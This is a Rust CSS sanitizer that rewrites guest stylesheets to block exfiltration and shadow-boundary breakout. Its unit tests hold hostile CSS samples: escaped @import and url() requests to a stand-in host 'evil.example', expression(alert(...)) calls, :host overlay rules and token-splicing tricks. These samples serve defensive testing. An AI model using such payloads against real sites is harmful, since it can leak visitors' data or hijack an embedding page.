//! Spec-aware CSS tokenizer and sandbox rewriter.
//!
//! Defends against CSS-based data exfiltration and shadow-boundary breakout:
//! - Decodes CSS backslash/hex escapes (`u\72l(...)` -> `url(...)`, `\40import` -> `@import`)
//! - Strips `@import` rules completely
//! - Rewrites every URL in `url(...)`, `src(...)`, and bare strings inside `image-set()`,
//!   `image()`, and `cross-fade()` through the caller's URL resolver (or `about:blank` if blocked)
//! - Neutralizes `:host`, `:host(...)`, and `:host-context(...)` so guest CSS can never style
//!   or overlay the embedding page's `<softn-app>` element
//! - Neutralizes legacy `expression(...)`
//! - Rewrites `body` / `html` / `:root` selectors cleanly inside `[data-softn-viewport]` scope
//! - Drops CSS comments

use serde::{Deserialize, Serialize};

const IMAGE_FUNCTIONS: &[&str] = &[
    "image-set",
    "-webkit-image-set",
    "image",
    "cross-fade",
    "-webkit-cross-fade",
];

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct SanitizedCss {
    pub css: String,
    pub referenced_urls: Vec<String>,
    pub blocked_urls: Vec<String>,
}

fn is_space(c: char) -> bool {
    matches!(c, ' ' | '\t' | '\n' | '\r' | '\x0c')
}

fn is_name_start(c: char) -> bool {
    c.is_ascii_alphabetic() || c == '_' || (c as u32) > 127
}

fn is_name_char(c: char) -> bool {
    c.is_ascii_alphanumeric() || matches!(c, '_' | '-') || (c as u32) > 127
}

fn read_escape(chars: &[char], at: usize) -> (char, usize) {
    let mut i = at + 1;
    if i >= chars.len() {
        return ('\u{FFFD}', i);
    }
    if chars[i].is_ascii_hexdigit() {
        let mut hex = String::with_capacity(6);
        while i < chars.len() && hex.len() < 6 && chars[i].is_ascii_hexdigit() {
            hex.push(chars[i]);
            i += 1;
        }
        if i < chars.len() {
            if chars[i] == '\r' && i + 1 < chars.len() && chars[i + 1] == '\n' {
                i += 2;
            } else if is_space(chars[i]) {
                i += 1;
            }
        }
        let code = u32::from_str_radix(&hex, 16).unwrap_or(0);
        let ch = if code == 0 || (0xd800..=0xdfff).contains(&code) {
            '\u{FFFD}'
        } else {
            char::from_u32(code).unwrap_or('\u{FFFD}')
        };
        return (ch, i);
    }
    (chars[i], i + 1)
}

fn starts_name(chars: &[char], at: usize) -> bool {
    let Some(&c) = chars.get(at) else {
        return false;
    };
    if is_name_start(c) {
        return true;
    }
    if c == '\\' {
        return chars
            .get(at + 1)
            .is_some_and(|&n| !matches!(n, '\n' | '\r' | '\x0c'));
    }
    if c == '-' {
        if let Some(&n) = chars.get(at + 1) {
            return is_name_start(n)
                || n == '-'
                || (n == '\\'
                    && chars
                        .get(at + 2)
                        .is_some_and(|&m| !matches!(m, '\n' | '\r' | '\x0c')));
        }
    }
    false
}

fn read_name(chars: &[char], at: usize) -> (String, usize) {
    let mut i = at;
    let mut name = String::new();
    while i < chars.len() {
        let c = chars[i];
        if is_name_char(c) {
            name.push(c);
            i += 1;
        } else if c == '\\'
            && chars
                .get(i + 1)
                .is_some_and(|&n| !matches!(n, '\n' | '\r' | '\x0c'))
        {
            let (ch, end) = read_escape(chars, i);
            name.push(ch);
            i = end;
        } else {
            break;
        }
    }
    (name, i)
}

fn read_string(chars: &[char], at: usize) -> (String, usize) {
    let quote = chars[at];
    let mut i = at + 1;
    let mut value = String::new();
    while i < chars.len() {
        let c = chars[i];
        if c == quote {
            return (value, i + 1);
        }
        if matches!(c, '\n' | '\r' | '\x0c') {
            return (value, i);
        }
        if c == '\\' {
            if i + 1 >= chars.len() {
                return (value, i + 1);
            }
            let next = chars[i + 1];
            if matches!(next, '\n' | '\x0c') {
                i += 2;
            } else if next == '\r' {
                i += if chars.get(i + 2) == Some(&'\n') { 3 } else { 2 };
            } else {
                let (ch, end) = read_escape(chars, i);
                value.push(ch);
                i = end;
            }
        } else {
            value.push(c);
            i += 1;
        }
    }
    (value, i)
}

fn encode_css_ident(name: &str) -> String {
    let mut out = String::with_capacity(name.len() + 4);
    for (idx, c) in name.chars().enumerate() {
        if (idx == 0 && c.is_ascii_digit())
            || (idx == 1 && name.starts_with('-') && c.is_ascii_digit())
        {
            use std::fmt::Write;
            let _ = write!(&mut out, "\\{:x} ", c as u32);
        } else if is_name_char(c) {
            out.push(c);
        } else if (c as u32) < 0x20 || c == '\x7f' {
            use std::fmt::Write;
            let _ = write!(&mut out, "\\{:x} ", c as u32);
        } else {
            out.push('\\');
            out.push(c);
        }
    }
    out
}

fn encode_css_string(text: &str) -> String {
    let mut out = String::with_capacity(text.len() + 2);
    out.push('"');
    for c in text.chars() {
        if c == '"' || c == '\\' {
            out.push('\\');
            out.push(c);
        } else if (c as u32) < 0x20 || c == '\x7f' {
            use std::fmt::Write;
            let _ = write!(&mut out, "\\{:x} ", c as u32);
        } else {
            out.push(c);
        }
    }
    out.push('"');
    out
}

fn skip_balanced(chars: &[char], at: usize) -> usize {
    let mut depth = 0usize;
    let mut i = at;
    while i < chars.len() {
        let c = chars[i];
        if c == '"' || c == '\'' {
            i = read_string(chars, i).1;
        } else if c == '\\' {
            i = read_escape(chars, i).1;
        } else if c == '/' && chars.get(i + 1) == Some(&'*') {
            i += 2;
            while i + 1 < chars.len() && !(chars[i] == '*' && chars[i + 1] == '/') {
                i += 1;
            }
            i = (i + 2).min(chars.len());
        } else {
            if c == '(' {
                depth += 1;
            } else if c == ')' {
                if depth <= 1 {
                    return i + 1;
                }
                depth -= 1;
            }
            i += 1;
        }
    }
    i
}

/// Skip an `@import ...;` statement up to its terminating `;` or `{...}` block.
fn skip_at_rule_statement(chars: &[char], at: usize) -> usize {
    let mut i = at;
    let mut brace_depth = 0usize;
    while i < chars.len() {
        let c = chars[i];
        if c == '"' || c == '\'' {
            i = read_string(chars, i).1;
        } else if c == '\\' {
            i = read_escape(chars, i).1;
        } else if c == '/' && chars.get(i + 1) == Some(&'*') {
            i += 2;
            while i + 1 < chars.len() && !(chars[i] == '*' && chars[i + 1] == '/') {
                i += 1;
            }
            i = (i + 2).min(chars.len());
        } else if c == '{' {
            brace_depth += 1;
            i += 1;
        } else if c == '}' {
            if brace_depth == 0 {
                return i;
            }
            brace_depth -= 1;
            i += 1;
            if brace_depth == 0 {
                return i;
            }
        } else if c == ';' && brace_depth == 0 {
            return i + 1;
        } else {
            i += 1;
        }
    }
    i
}

/// Read the URL argument inside `url(...)` or `src(...)` starting right after `(`.
fn read_url_arg(chars: &[char], at: usize) -> (String, usize) {
    let mut i = at;
    while i < chars.len() && is_space(chars[i]) {
        i += 1;
    }
    if i >= chars.len() {
        return (String::new(), i);
    }
    if chars[i] == '"' || chars[i] == '\'' {
        let (val, end) = read_string(chars, i);
        let close = skip_balanced(chars, at.saturating_sub(1));
        return (val, close.max(end));
    }
    // Unquoted URL token
    let mut raw = String::new();
    while i < chars.len() {
        let c = chars[i];
        if c == ')' {
            return (raw.trim().to_string(), i + 1);
        }
        if c == '\\' {
            let (ch, end) = read_escape(chars, i);
            raw.push(ch);
            i = end;
        } else {
            raw.push(c);
            i += 1;
        }
    }
    (raw.trim().to_string(), i)
}

/// Check whether the token stream from `at` reaches `{` (a selector block start) before `;` or `}`.
/// Bounded to 2048 lookahead chars to prevent quadratic blowup on brace-less inputs.
fn looks_like_selector_ahead(chars: &[char], at: usize) -> bool {
    let mut j = at;
    let limit = (at + 2048).min(chars.len());
    let mut pdepth = 0usize;
    while j < limit {
        let ch = chars[j];
        if ch == '"' || ch == '\'' {
            j = read_string(chars, j).1;
            continue;
        }
        if ch == '/' && chars.get(j + 1) == Some(&'*') {
            j += 2;
            while j + 1 < limit && !(chars[j] == '*' && chars[j + 1] == '/') {
                j += 1;
            }
            j = (j + 2).min(limit);
            continue;
        }
        if ch == '(' || ch == '[' {
            pdepth += 1;
        } else if ch == ')' || ch == ']' {
            pdepth = pdepth.saturating_sub(1);
        } else if pdepth == 0 {
            if ch == '{' {
                return true;
            }
            if ch == ';' || ch == '}' {
                return false;
            }
        }
        j += 1;
    }
    false
}

/// Sanitize a CSS stylesheet or inline `style` value.
///
/// `resolve_url` receives each discovered CSS asset URL and returns `Some(safe_url)` to rewrite
/// it or `None` to block it (replaced with `about:blank`).
pub fn sanitize_css<F>(css: &str, mut resolve_url: F) -> SanitizedCss
where
    F: FnMut(&str) -> Option<String>,
{
    let chars: Vec<char> = css.chars().collect();
    let mut out = String::with_capacity(css.len());
    let mut referenced_urls = Vec::new();
    let mut blocked_urls = Vec::new();
    let mut image_fn_depths: Vec<usize> = Vec::new();
    let mut type_fn_depths: Vec<usize> = Vec::new();
    let mut paren_depth: usize = 0;
    let mut in_at_prelude = false;

    let mut i = 0;
    while i < chars.len() {
        let c = chars[i];

        // 1. Strip CSS comments
        if c == '/' && chars.get(i + 1) == Some(&'*') {
            i += 2;
            while i + 1 < chars.len() && !(chars[i] == '*' && chars[i + 1] == '/') {
                i += 1;
            }
            i = (i + 2).min(chars.len());
            out.push(' ');
            continue;
        }

        // 2. At-rules: strip `@import` completely (even with escapes like `@\69mport`)
        if c == '@' && starts_name(&chars, i + 1) {
            let (name, end) = read_name(&chars, i + 1);
            let lower = name.to_ascii_lowercase();
            if lower == "import" {
                i = skip_at_rule_statement(&chars, end);
                // Emit whitespace separator so adjacent tokens cannot splice across a stripped `@import`.
                out.push(' ');
                continue;
            }
            in_at_prelude = true;
            out.push('@');
            out.push_str(&encode_css_ident(&name));
            i = end;
            continue;
        }

        // 3. Neutralize `:host`, `:host(...)`, `:host-context(...)` so guest CSS can never style the embedding host,
        // and rewrite `:root` -> `[data-softn-docroot]` so CSS custom properties and `html body` selectors match inside the ShadowRoot.
        // Only consume the following identifier for those pseudo-classes so spaceless declarations like
        // `background:url(...)` or `width:expression(...)` still pass through Step 5!
        if c == ':' && starts_name(&chars, i + 1) {
            let (name, end) = read_name(&chars, i + 1);
            let lower = name.to_ascii_lowercase();
            if lower == "host" || lower == "host-context" {
                if chars.get(end) == Some(&'(') {
                    i = skip_balanced(&chars, end);
                } else {
                    i = end;
                }
                // Selector that never matches anything
                out.push_str(":where(.softn-never-host)");
                continue;
            }
            if lower == "root" && !in_at_prelude && paren_depth == 0 && looks_like_selector_ahead(&chars, end) {
                out.push_str("[data-softn-docroot]");
                i = end;
                continue;
            }
            out.push(':');
            i += 1;
            continue;
        }

        // 4. Quoted strings — inside `image-set()`, `image()`, `cross-fade()`, bare strings (at any
        // nested paren depth outside `type(...)`) can be resolved as external image URLs.
        if c == '"' || c == '\'' {
            let (val, end) = read_string(&chars, i);
            let in_image_fn = !image_fn_depths.is_empty() && type_fn_depths.is_empty();
            if in_image_fn {
                referenced_urls.push(val.clone());
                match resolve_url(&val) {
                    Some(safe) => out.push_str(&encode_css_string(&safe)),
                    None => {
                        blocked_urls.push(val);
                        out.push_str("\"about:blank\"");
                    }
                }
            } else {
                out.push_str(&encode_css_string(&val));
            }
            i = end;
            continue;
        }

        // 5. Identifiers & functions (`url(...)`, `src(...)`, `image-set(...)`, `expression(...)`)
        if starts_name(&chars, i) {
            let (name, end) = read_name(&chars, i);
            let lower = name.to_ascii_lowercase();
            if chars.get(end) == Some(&'(') {
                if lower == "url" || lower == "src" {
                    let (url_val, after_paren) = read_url_arg(&chars, end + 1);
                    referenced_urls.push(url_val.clone());
                    match resolve_url(&url_val) {
                        Some(safe) => {
                            out.push_str(&lower);
                            out.push('(');
                            out.push_str(&encode_css_string(&safe));
                            out.push(')');
                        }
                        None => {
                            blocked_urls.push(url_val);
                            out.push_str(&lower);
                            out.push_str("(\"about:blank\")");
                        }
                    }
                    i = after_paren;
                    continue;
                }
                if lower == "expression"
                    || lower == "-moz-binding"
                    || (!image_fn_depths.is_empty() && matches!(lower.as_str(), "var" | "env" | "attr"))
                {
                    i = skip_balanced(&chars, end);
                    out.push_str("none");
                    continue;
                }
                paren_depth += 1;
                if IMAGE_FUNCTIONS.contains(&lower.as_str()) {
                    image_fn_depths.push(paren_depth);
                } else if !image_fn_depths.is_empty() && lower == "type" {
                    type_fn_depths.push(paren_depth);
                }
                out.push_str(&encode_css_ident(&name));
                out.push('(');
                i = end + 1;
                continue;
            }
            if !in_at_prelude && paren_depth == 0 && (lower == "html" || lower == "body") {
                let prev_ch = if i > 0 { Some(chars[i - 1]) } else { None };
                let prev_is_sel_boundary = prev_ch.is_none()
                    || matches!(
                        prev_ch,
                        Some(' ' | '\t' | '\n' | '\r' | ',' | '{' | '}' | ';' | '>' | '+' | '~')
                    );
                if prev_is_sel_boundary && looks_like_selector_ahead(&chars, end) {
                    if lower == "html" {
                        out.push_str("[data-softn-docroot]");
                    } else {
                        out.push_str("[data-softn-viewport]");
                    }
                    i = end;
                    continue;
                }
            }
            out.push_str(&encode_css_ident(&name));
            i = end;
            continue;
        }

        if c == '(' {
            paren_depth += 1;
        } else if c == ')' {
            if image_fn_depths.last().copied() == Some(paren_depth) {
                image_fn_depths.pop();
            }
            if type_fn_depths.last().copied() == Some(paren_depth) {
                type_fn_depths.pop();
            }
            paren_depth = paren_depth.saturating_sub(1);
        } else if paren_depth == 0 && (c == '{' || c == ';') {
            in_at_prelude = false;
        }

        out.push(c);
        i += 1;
    }

    SanitizedCss {
        css: out,
        referenced_urls,
        blocked_urls,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn blocks_escaped_url_import_and_host_breakout() {
        let evil = r#"
            @\69mport "https://evil.example/leak.css";
            :host { position: fixed; inset: 0; }
            :host-context(.dark) { color: red; }
            .a { background: u\72l(https://evil.example/track.png); }
            .b { background-image: image-set("https://evil.example/a.png" 1x, "./ok.png" 2x); }
            .c { width: expression(alert(1)); }
            .d { background-image:url("./sprite.png");height:expression(alert(2)); }
        "#;
        let res = sanitize_css(evil, |u| {
            if u.starts_with("./") {
                Some(format!("blob:safe/{u}"))
            } else {
                None
            }
        });
        assert!(!res.css.contains("@import"));
        assert!(!res.css.contains("evil.example"));
        assert!(!res.css.contains(":host {"));
        assert!(!res.css.contains("expression("));
        assert!(res.css.contains("blob:safe/./ok.png"));
        assert!(res.css.contains("blob:safe/./sprite.png"));
        assert_eq!(res.blocked_urls.len(), 2);
    }

    #[test]
    fn scopes_root_html_and_body_selectors_inside_shadow_viewport() {
        let css = ":root { --k-accent: #8c3413; } html, body { margin: 0; font-family: body; } html body { color: var(--k-accent); } @keyframes body { from { opacity: 0; } to { opacity: 1; } }";
        let res = sanitize_css(css, |_| None);
        assert!(res.css.contains("[data-softn-docroot] { --k-accent: #8c3413; }"), "got: {}", res.css);
        assert!(res.css.contains("[data-softn-docroot], [data-softn-viewport] { margin: 0; font-family: body; }"), "got: {}", res.css);
        assert!(res.css.contains("[data-softn-docroot] [data-softn-viewport] { color: var(--k-accent); }"), "got: {}", res.css);
        assert!(res.css.contains("@keyframes body {"), "got: {}", res.css);
    }

    #[test]
    fn preserves_tailwind_escaped_selectors() {
        let css = r#"@media (min-width: 768px) { .md\:flex-row { flex-direction: row; } .lg\:grid-cols-3 { grid-template-columns: repeat(3, minmax(0, 1fr)); } .bg-black\/50 { background: rgb(0 0 0 / 0.5); } .w-\[320px\] { width: 320px; } .p-2\.5 { padding: 0.625rem; } }"#;
        let res = sanitize_css(css, |_| None);
        assert!(res.css.contains(r#".md\:flex-row"#), "got: {}", res.css);
        assert!(res.css.contains(r#".lg\:grid-cols-3"#), "got: {}", res.css);
        assert!(res.css.contains(r#".bg-black\/50"#), "got: {}", res.css);
        assert!(res.css.contains(r#".w-\[320px\]"#), "got: {}", res.css);
        assert!(res.css.contains(r#".p-2\.5"#), "got: {}", res.css);
    }

    #[test]
    fn blocks_escaped_function_quote_breakout_and_preserves_custom_prop_root_value() {
        let evil = r#".x { content: \22 () "; background: url(https://evil.example/leak); "; --x:root; }"#;
        let res = sanitize_css(evil, |_| None);
        // The escaped quote in the function name must stay escaped (\"), never opening a raw CSS string!
        assert!(res.css.contains(r#"\"("#), "got: {}", res.css);
        assert!(!res.css.contains("(\"https://evil.example/leak\")"), "got: {}", res.css);
        assert!(res.css.contains("--x:root;"), "got: {}", res.css);
    }

    #[test]
    fn blocks_import_token_splicing() {
        let evil = "@imp@import;ort \"https://evil.example/a.css\"; .x { background: ur@import;l(https://evil.example/b.png); } :ho@import;st { color: red; }";
        let res = sanitize_css(evil, |_| None);
        assert!(!res.css.to_ascii_lowercase().contains("@import"), "got: {}", res.css);
        assert!(!res.css.to_ascii_lowercase().contains("url(https://evil.example"), "got: {}", res.css);
        assert!(!res.css.to_ascii_lowercase().contains(":host"), "got: {}", res.css);
    }
}
